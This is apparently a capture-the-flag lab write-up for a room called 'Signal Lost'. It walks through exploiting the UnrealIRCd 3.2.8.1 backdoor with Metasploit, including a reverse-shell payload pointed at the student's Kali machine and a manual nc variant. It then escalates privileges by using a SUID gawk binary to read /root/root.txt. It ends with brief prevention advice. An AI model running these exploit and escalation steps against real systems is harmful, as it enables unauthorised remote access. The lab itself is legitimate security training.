# Signal Lost

A **network** room (Medium). RetroChat still runs the relay server its old community loved, on the original software from years ago. Nobody has updated it. The admin swears it is harmless because "it is just a chat server".

Find the relay, find what version it runs, and see what that old version lets a stranger do.

## How the room works

One container (with root inside itself only) runs a website on port 80 and a chat relay on port 6667 that answers as **UnrealIRCd 3.2.8.1** — the version with the well-known backdoor (CVE-2010-2075). The relay answers enough of the IRC handshake that the real Metasploit module recognises it and fires; the backdoor runs a command, so the exploit's reverse shell connects back to the student's Kali (reachable as `kali`). The shell lands as the unprivileged `ircd` user. `gawk` is SUID root, which is enough to read the root-only flag. Both flags are new in every lab.

## Walkthrough (spoilers)

### On the relay

**What you see.** A retro chat page and, on a scan, a service on port 6667.

**What it tells you.** `nmap -sV` reads the banner: `UnrealIRCd 3.2.8.1`. That exact version shipped with a backdoor for months in 2010. `searchsploit unreal` and Metasploit both have it.

**What to do (in Kali).**

1. Find the version:

   ```bash
   nmap -sV -p- signal-lost
   ```

2. Use the Metasploit module. `kali` is the name of your own machine on the lab network, so it is your `LHOST`:

   ```bash
   msfconsole -q
   use exploit/unix/irc/unreal_ircd_3281_backdoor
   set RHOSTS signal-lost
   set PAYLOAD cmd/unix/reverse_python
   set LHOST kali
   set LPORT 4444
   run
   ```

   A session opens. (By hand it is the same idea: `nc signal-lost 6667`, then a line `AB;` followed by a reverse-shell command.)

3. You are the `ircd` user. Read the shift token:

   ```bash
   cat /home/ircd/relay.txt
   ```

### Relay operator

**What you see.** As `ircd` you cannot read `/root/root.txt`.

**What it tells you.** Look for a program that runs with root's power for anyone:

```bash
find / -perm -4000 -type f 2>/dev/null
```

`/usr/bin/gawk` is SUID root. [GTFOBins](https://gtfobins.github.io/gtfobins/gawk/) lists what a SUID `gawk` can do.

**What to do.** This is a minimal (musl) system, where a shell started from `gawk` drops the extra power — so instead of spawning a shell, use `gawk` itself to read the file, which it does as root:

```bash
gawk '{print}' /root/root.txt
```

The operator key is the second flag.

## How to prevent it

Never run internet-facing software years out of date, and never leave a tool like `gawk`, `find` or `vim` SUID root. Each is a direct path to the whole machine.

## Check and build

```powershell
python tools/build.py signal-lost
```

This room has no `solve.py`: it is solved with Metasploit from Kali, not from the solver image. Try it from a lab's Kali.
